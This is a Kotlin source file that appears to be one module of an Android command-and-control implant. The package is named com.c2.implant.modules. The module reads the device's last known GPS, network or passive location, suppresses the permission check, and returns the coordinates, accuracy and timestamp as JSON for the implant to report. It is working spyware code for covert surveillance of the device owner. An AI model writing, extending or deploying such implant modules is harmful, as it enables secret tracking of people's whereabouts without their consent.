package com.c2.implant.modules

import android.annotation.SuppressLint
import android.content.Context
import android.location.LocationManager
import kotlinx.serialization.json.*
import kotlinx.coroutines.suspendCancellableCoroutine
import kotlin.coroutines.resume

class LocationModule : Module {
    override val name = "location"

    @SuppressLint("MissingPermission")
    override suspend fun execute(ctx: Context,
                                 args: JsonObject): JsonObject =
        suspendCancellableCoroutine { cont ->
            try {
                val lm = ctx.getSystemService(Context.LOCATION_SERVICE)
                    as LocationManager
                val providers = listOf(
                    LocationManager.GPS_PROVIDER,
                    LocationManager.NETWORK_PROVIDER,
                    LocationManager.PASSIVE_PROVIDER,
                )
                var last: android.location.Location? = null
                for (p in providers) {
                    try {
                        val l = lm.getLastKnownLocation(p)
                        if (l != null && (last == null || l.time > last!!.time))
                            last = l
                    } catch (_: Exception) {}
                }
                if (last == null) {
                    cont.resume(err("no_fix"))
                } else {
                    cont.resume(buildJsonObject {
                        put("status", "ok")
                        put("lat", last!!.latitude)
                        put("lon", last!!.longitude)
                        put("acc", last!!.accuracy.toDouble())
                        put("provider", last!!.provider ?: "")
                        put("time", last!!.time)
                    })
                }
            } catch (t: Throwable) {
                cont.resume(err("loc_failed:${t.message}"))
            }
        }

    private fun err(m: String) = buildJsonObject {
        put("status", "error"); put("error", m)
    }
}
